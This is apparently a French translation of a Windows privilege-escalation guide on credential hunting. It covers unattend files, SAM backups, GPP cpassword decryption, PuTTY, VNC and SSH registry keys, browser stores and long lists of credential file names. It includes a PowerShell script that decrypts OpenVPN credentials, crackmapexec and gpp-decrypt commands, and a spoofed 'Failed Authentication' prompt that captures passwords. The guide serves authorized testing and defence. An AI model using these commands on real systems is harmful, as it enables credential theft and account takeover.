Si l’on soupçonne qu’un classeur partagé lisible contient des données de compte, distinguez le **chiffrement du fichier** de la protection des feuilles de calcul ou des colonnes masquées. [Microsoft indique](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) que la protection des feuilles de calcul contrôle les modifications et ne constitue pas une fonctionnalité de sécurité ; à elle seule, elle ne permet pas d’établir que le contenu du classeur est chiffré. N’examinez que les fichiers pertinents auxquels vous êtes autorisé à accéder et évitez d’afficher des secrets potentiels lors d’une énumération générale. Un chemin d’accès lisible vers un fichier `.xlsx`, une feuille protégée ou une colonne masquée ne prouve à lui seul ni la présence d’identifiants ni l’existence de privilèges supérieurs pour un compte ; vérifiez séparément les données réelles et les droits actuels du compte.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Correctifs de modifications conservés par le serveur CI

Un serveur CI peut conserver les modifications de code source soumises dans son répertoire de données même après la fin de la compilation. [TeamCity indique](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) que `system/changes` sert au stockage des modifications issues des exécutions à distance ; le répertoire de données peut être configuré et ne se trouve pas nécessairement sous `ProgramData`. Un correctif lisible peut conserver les références supprimées ou ajoutées à un fichier d’identifiants, à une clé de chiffrement ou à un script qui utilise les deux. Par exemple, un flux de travail PowerShell `ConvertTo-SecureString -Key` nécessite la clé AES ainsi que la chaîne chiffrée ; [Microsoft indique](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) que la clé est fournie séparément. Examinez d’abord uniquement les noms de correctifs accessibles, puis inspectez le contenu pertinent avec l’autorisation requise, sans afficher de secrets dans les sorties d’énumération courantes. Un chemin de correctif, une valeur chiffrée ou une référence à une clé ne prouve pas à lui seul l’existence d’identifiants valides ni d’un accès à des privilèges supérieurs. Restreignez les ACL des répertoires de données et évitez d’inclure des secrets dans les modifications de compilation.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Rotation personnalisée du mot de passe de l’administrateur local

Un outil maison de rotation des mots de passe peut stocker un mot de passe chiffré d’administrateur local dans un service local, tout en conservant les identifiants de son magasin de données dans un fichier `.env` lisible ou à côté du binaire de mise à jour. Examinez ensemble la tâche planifiée du programme de mise à jour, le compte, les ACL de configuration, l’écouteur et les autorisations du magasin de données. Un magasin de données accessible uniquement via loopback reste joignable par un utilisateur local disposant d’identifiants valides, mais l’authentification seule ne prouve pas qu’il est autorisé à lire les enregistrements concernés. Si la graine de chiffrement ou le matériel de clé est accessible à côté du texte chiffré, examinez la dérivation exacte de la clé avant de vous fier au chiffrement. Un mécanisme qui dérive de manière déterministe une clé AES à partir d’une graine exposée à l’aide de [`math/rand`](https://pkg.go.dev/math/rand) de Go ne convient pas à la protection de ce mot de passe ; Go indique que ce paquet ne convient pas à la génération de nombres aléatoires sensibles du point de vue de la sécurité. Vérifiez que tout mot de passe récupéré est à jour et appartient à un compte du groupe Administrateurs local avant de le considérer comme une voie d’escalade. Une tâche planifiée, un chemin `.env` ou un bloc chiffré ne prouve à lui seul aucune de ces conditions. N’incluez pas les mots de passe ni le matériel de clé dans les sorties d’énumération courantes.

Utilisez [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) pour gérer les mots de passe des administrateurs locaux. Son stockage dans un annuaire ou adossé à Entra et ses contrôles d’accès diffèrent de ceux d’un magasin de données local personnalisé ; les [rôles Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) déterminent également si un utilisateur authentifié du magasin de données peut lire un index spécifique.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Archives de plug-ins de serveur Java et réutilisation des identifiants

Certains plug-ins de serveur Java sont distribués sous forme d’archives JAR dans le répertoire `plugins` d’un serveur. Un plug-in personnalisé lisible peut contenir une configuration ou du bytecode intégrant un identifiant de service. N’examinez l’archive qu’avec l’autorisation requise et n’incluez pas les secrets récupérés dans les sorties d’énumération courantes. Un chemin de plug-in ne prouve pas à lui seul qu’un secret existe, et un mot de passe de service récupéré ne permet d’obtenir des privilèges supérieurs que s’il est également valide pour un compte plus privilégié. Vérifiez les ACL des fichiers concernés et remplacez les identifiants réutilisés par des secrets distincts. Consultez le [guide d’installation des plugins de PaperMC](https://docs.papermc.io/paper/adding-plugins/) pour connaître l’organisation des répertoires et la [documentation Oracle sur les fichiers JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) pour leur contenu.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Identifiants de la base de données intégrée d’Openfire

Une installation d’Openfire utilisant sa base de données intégrée peut conserver `openfire.script` dans `Openfire\embedded-db`. Si le compte actuel peut le lire, examinez ensemble les enregistrements `OFUSER` et la propriété `passwordKey`. La [documentation d’Openfire sur les fournisseurs d’utilisateurs](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) indique que les mots de passe peuvent être stockés en texte brut ou chiffrés à l’aide d’une clé conservée dans cette propriété. Un mot de passe récupéré n’est pertinent pour une élévation de privilèges que s’il est toujours valide pour une identité plus privilégiée ; le nom du fichier ne prouve à lui seul ni l’accès en lecture ni la réutilisation des identifiants. Le chemin constitue un indice d’inventaire ; évitez donc d’inclure le contenu de la base de données et les identifiants dans les résultats d’énumération courants.

Le fichier distinct `Openfire\conf\openfire.xml` peut révéler les ports configurés pour la console d’administration et son interface d’écoute, même si une base de données externe est utilisée. Openfire lie généralement sa console d’administration à l’interface de bouclage ; un compte local peut néanmoins accéder à cette adresse si le service d’écoute est actif. Vérifiez conjointement le service d’écoute effectif, le rôle d’administrateur autorisé, la politique de téléversement des plugins et l’identité du service Openfire. Un administrateur autorisé à installer un plugin peut faire exécuter le code de celui-ci dans le contexte du service, qui peut disposer de privilèges élevés lorsque le service s’exécute sous LocalSystem. Un mot de passe de compte correspondant ou un chemin de configuration lisible ne prouve à lui seul ni l’accès à la console d’administration ni l’exécution de code. Consultez le [guide du fournisseur sur l’installation et la gestion des plugins](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) et la [propriété de l’API de téléversement des plugins](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Configuration du serveur de gestion forensique

Les configurations du serveur Velociraptor, généralement nommées `server.config.yaml`, peuvent contenir `CA.private_key`, la clé privée de l’autorité de certification interne. Si un utilisateur disposant de privilèges inférieurs peut lire cette clé, il peut être en mesure de créer un certificat client d’API. La possibilité d’obtenir des privilèges supérieurs dépend des rôles des utilisateurs sur le serveur, de l’accessibilité de l’API et de l’identité utilisée pour exécuter le serveur ou l’agent cible. Une configuration client contient d’autres éléments ; en trouver une ne prouve pas l’accès à l’autorité de certification du serveur. Certains déploiements conservent la clé privée de l’autorité de certification hors ligne ; une configuration de serveur lisible peut donc ne pas contenir la clé de signature.

Sur un serveur Windows, examinez la liste de contrôle d’accès de la configuration du **serveur** dans son répertoire d’installation ainsi que toute copie de sauvegarde protégée. Elle peut se trouver, par exemple, dans `%ProgramFiles%\VelociraptorServer\server.config.yaml` ; si le chemin configuré pour le service est différent, utilisez celui-ci. Vérifiez que l’identité actuelle peut lire le fichier et que `CA.private_key` y figure bien. Évitez d’afficher la clé privée dans les journaux ou les résultats d’énumération. Le processus `config api_client` du fournisseur utilise la clé de l’autorité de certification (CA) pour émettre un certificat client, mais un rôle effectif côté serveur est également nécessaire ; en créer ou en modifier un peut nécessiter un accès en écriture au datastore ou un redémarrage. Une identité de serveur privilégiée existante peut offrir une possibilité même lorsque ces écritures ne sont pas disponibles. Les requêtes API disposant de droits d’exécution s’exécutent dans le contexte du serveur ou de l’agent concerné, qui peut être fortement privilégié.

Protégez la configuration du serveur et les sauvegardes à l’aide de listes de contrôle d’accès (ACL) restrictives, gardez hors ligne la clé de signature de l’autorité de certification lorsque c’est possible, et limitez les rôles API et l’accès aux interfaces d’écoute. Consultez la [documentation de l’API Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) et les [recommandations de configuration de sécurité](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Identifiants Putty

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY est un gestionnaire de sessions distinct. Son magasin chiffré natif peut se trouver dans `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, tandis qu’une sauvegarde de session exportée peut s’appeler `sessions-backup.dat` et être stockée ailleurs. Le [guide d’exportation de SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) indique que les exportations sont chiffrées par mot de passe et peuvent contenir des sessions, des clés, des scripts, des étiquettes et des relations ; son [forum d’assistance](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) indique où se trouve le magasin natif. Vérifiez d’abord les autorisations et les chemins d’accès aux fichiers. La présence de l’un ou l’autre fichier ne révèle pas son mot de passe et ne prouve pas qu’un identifiant enregistré est toujours valide ou dispose de privilèges plus élevés.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Clés d’hôte SSH Putty

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Clés SSH dans le registre

Les clés privées SSH peuvent être stockées dans la clé de registre `HKCU\Software\OpenSSH\Agent\Keys` ; vous devriez donc vérifier si elle contient quelque chose d’intéressant :

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Si vous trouvez une entrée dans ce chemin, il s’agit probablement d’une clé SSH enregistrée. Elle est stockée sous forme chiffrée, mais peut être facilement déchiffrée à l’aide de [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Pour en savoir plus sur cette technique : [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Si le service `ssh-agent` n’est pas en cours d’exécution et que vous souhaitez qu’il démarre automatiquement au démarrage, exécutez :

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Il semble que cette technique ne soit plus valable. J’ai essayé de créer des clés SSH, de les ajouter avec `ssh-add`, puis de me connecter à une machine via SSH. Le registre HKCU\Software\OpenSSH\Agent\Keys n’existe pas et Procmon n’a pas détecté l’utilisation de `dpapi.dll` pendant l’authentification par clé asymétrique.

### <span class="translation-source-anchor" id="unattended-files"></span>Fichiers de configuration sans assistance

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Vous pouvez également rechercher ces fichiers avec **Metasploit** : _post/windows/gather/enum_unattend_

Exemple de contenu :

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Sauvegardes SAM et SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Les fichiers de sauvegarde lisibles d’images Windows (`.wim`) peuvent également contenir les ruches hors ligne `SAM`, `SECURITY` et `SYSTEM`. Donnez la priorité aux répertoires de sauvegarde ou d’image accessibles localement et examinez les **noms des éléments** d’une image avant d’en extraire quoi que ce soit ; le seul nom de fichier `.wim` ne prouve pas que des ruches sont exposées, et les images courantes `install.wim`, `boot.wim` et de récupération sont souvent de fausses pistes. Un partage SMB constitue un chemin d’accès distinct et ne doit être vérifié que si ce partage est dans le périmètre. Consultez les [recommandations de Microsoft sur les images Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) et la [référence des fichiers de ruches du Registre](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Identifiants cloud

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>Liste des sites McAfee.xml

Recherchez un fichier nommé **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Mot de passe GPP mis en cache

Une fonctionnalité permettait auparavant de déployer des comptes d’administrateur local personnalisés sur un groupe de machines à l’aide des préférences de stratégie de groupe (GPP). Cependant, cette méthode présentait d’importantes failles de sécurité. Premièrement, les objets de stratégie de groupe (GPO), stockés sous forme de fichiers XML dans SYSVOL, étaient accessibles à tous les utilisateurs du domaine. Deuxièmement, les mots de passe contenus dans ces GPP, chiffrés avec AES256 à l’aide d’une clé par défaut documentée publiquement, pouvaient être déchiffrés par tout utilisateur authentifié. Cela représentait un risque sérieux, car les utilisateurs pouvaient ainsi obtenir des privilèges élevés.

Pour atténuer ce risque, une fonction a été développée afin de rechercher les fichiers GPP mis en cache localement contenant un champ « cpassword » non vide. Lorsqu’un tel fichier est trouvé, la fonction déchiffre le mot de passe et renvoie un objet PowerShell personnalisé. Cet objet inclut des informations sur le GPP et l’emplacement du fichier, ce qui facilite l’identification et la correction de cette vulnérabilité de sécurité.

Recherchez ces fichiers dans `C:\ProgramData\Microsoft\Group Policy\history` ou dans _**C:\Documents et Settings\All Users\Application Data\Microsoft\Group Policy\history** (avant Windows Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Pour déchiffrer le cPassword :**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Utilisez crackmapexec pour récupérer les mots de passe :

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Configuration Web IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Exemple de fichier web.config contenant des identifiants :

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Archives de sauvegarde dans une racine Web IIS

Une ancienne sauvegarde ZIP placée directement dans une racine Web publiée peut exposer d’anciens fichiers de configuration et des identifiants réutilisables. Vérifiez le chemin physique configuré pour le site et si l’archive est réellement accessible via HTTP avant de considérer qu’il s’agit d’une exposition. Le chemin par défaut `C:\inetpub\wwwroot` n’est qu’un emplacement possible. Un rapide inventaire local permet de répertorier les noms et les tailles sans ouvrir les archives :

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Le nom d’une archive ne prouve ni qu’elle contient un secret ni qu’un identifiant récupéré confère des privilèges plus élevés.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Identifiants OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Journaux

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Demander des identifiants

Vous pouvez toujours **demander à l’utilisateur de saisir ses identifiants, voire ceux d’un autre utilisateur** si vous pensez qu’il les connaît (notez que **demander** directement au client ses **identifiants** est vraiment **risqué**) :

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Noms de fichiers susceptibles de contenir des identifiants**

Fichiers connus pour avoir contenu autrefois des **mots de passe** en **texte clair** ou en **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Variante de la liste de noms de fichiers sans l’extension Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Les bases de données Password Safe v3 utilisent généralement l’extension `.psafe3`. Traitez tout nom de fichier correspondant comme une piste vers un coffre chiffré ; sa présence ne signifie pas que vous pouvez le lire, le déverrouiller ou utiliser les identifiants qu’il contient. Lors de l’examen de l’emplacement de ces fichiers, vérifiez les profils utilisateur accessibles et les racines de partage de fichiers configurées.

Un fichier KeePass `.kdbx` lisible n’est lui aussi qu’une piste vers un coffre chiffré. Pour le déverrouiller, il faut le mot de passe maître réel ainsi que tout fichier-clé ou facteur de compte configuré. Si, lors d’un examen autorisé, une entrée contient une paire de hachages LM:NT, vérifiez le compte indiqué et assurez-vous que le hachage NT est à jour et accepté par le service NTLM cible avant d’envisager le [pass-the-hash](../ntlm/README.md#pass-the-hash). Une entrée de coffre ne confère pas à elle seule les droits Administrateur ou SYSTEM ; l’accès au service distant, les droits du compte et toute étape distincte d’exécution du service doivent également être disponibles. L’inventaire doit indiquer le chemin du coffre et sa lisibilité, sans afficher la base de données ni les identifiants stockés.

Recherchez tous les fichiers proposés :

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Variante de la commande de recherche sans l’extension Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Identifiants dans la Corbeille

Vous devriez également vérifier la Corbeille pour y rechercher des identifiants

Vérifiez les éléments accessibles de la Corbeille à la recherche de sauvegardes supprimées et d’archives de configuration, ainsi que de fichiers dont le nom mentionne explicitement des identifiants. Une sauvegarde utile au format `.7z`, `.zip` ou `.rar` peut dater de plusieurs mois et porter un nom de fichier ordinaire. Windows stocke le chemin d’origine et la date de suppression dans un enregistrement `$I`, et le fichier supprimé dans l’entrée `$R` associée ; examinez les métadonnées et vérifiez que l’identité actuelle dispose d’un accès en lecture avant d’ouvrir une archive. La visibilité dépend du volume, du SID utilisateur et des autorisations sur les fichiers ; une liste vide ne prouve donc pas qu’aucune sauvegarde récupérable n’existe. Considérez le nom d’une archive comme une piste à examiner, et non comme la preuve qu’elle contient un secret valide.

Un fichier `.pfx` supprimé mais accessible peut également constituer une piste de **signature de code** . S’il contient une clé privée accessible, celle-ci peut signer un script PowerShell modifié ; [PowerShell nécessite un certificat de signature de code avec une clé privée](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), et [les règles AppLocker basées sur l’éditeur évaluent l’identité du signataire et la portée de la règle](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Une exécution entre comptes nécessite que l’identité actuelle puisse modifier le script concerné, qu’une règle effective accepte la signature obtenue pour ce script et le compte cible, et qu’une tâche planifiée ou un autre processus disposant de privilèges supérieurs l’exécute réellement. Un nom de fichier `.pfx`, le sujet d’un certificat ou un script modifiable ne suffisent pas, à eux seuls, à établir cette chaîne. Examinez les métadonnées, les listes de contrôle d’accès, la stratégie et la commande planifiée avant d’ouvrir des données de clé privée ou de déclencher la tâche.

Examinez également les bases de données de profils des clients de messagerie accessibles, les notes et les fichiers reçus à la recherche d’indices sur des identifiants. Une exportation de clé de récupération BitLocker peut être stockée au format HTML ou TXT, parfois dans une archive de sauvegarde nommée. Ces éléments peuvent donner accès à un volume de données chiffré distinct contenant d’anciennes sauvegardes ; n’examinez le volume et l’archive que si vous y êtes autorisé. Si une sauvegarde comprend `NTDS.dit`, la récupération hors ligne des identifiants de domaine nécessite également la ruche `SYSTEM` correspondante, comme indiqué dans le [flux de travail relatif aux sauvegardes et aux groupes privilégiés](../active-directory-methodology/privileged-groups-and-token-privileges.md). Les noms de fichiers et un volume verrouillé ne suffisent pas à établir qu’une clé de récupération utilisable ou une sauvegarde du domaine existe.

Pour **récupérer les mots de passe** enregistrés par plusieurs programmes, vous pouvez utiliser : [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Dans le Registre

**Autres clés de Registre susceptibles de contenir des identifiants**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Extraire les clés OpenSSH du Registre.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Historique des navigateurs

Vérifiez la présence de bases de données dans lesquelles sont stockés les mots de passe de **Chrome ou Firefox** .\
Vérifiez la présence de bases de données dans lesquelles sont stockés les mots de passe de **Chrome, Edge ou Firefox** .\
Vérifiez également l’historique, les signets et les favoris des navigateurs : certains **mots de passe peuvent** s’y trouver.

Pour le profil **Default** standard Edge de l’utilisateur actuel, `Login Data` se trouve dans `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, tandis que `Local State` se trouve dans son répertoire parent, `User Data`. [Microsoft documente l’emplacement du profil par défaut](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars) ; un autre profil ou une stratégie `UserDataDir` peut le déplacer. La présence de fichiers indique seulement une piste vers un magasin d’identifiants : vérifiez que les fichiers sont lisibles, que vous disposez du contexte DPAPI de l’utilisateur concerné ou d’autres éléments de clé autorisés, et qu’un identifiant enregistré appartient à un compte doté de privilèges supérieurs. Une simple énumération des chemins n’exige pas d’ouvrir la base de données ni d’afficher les mots de passe déchiffrés.

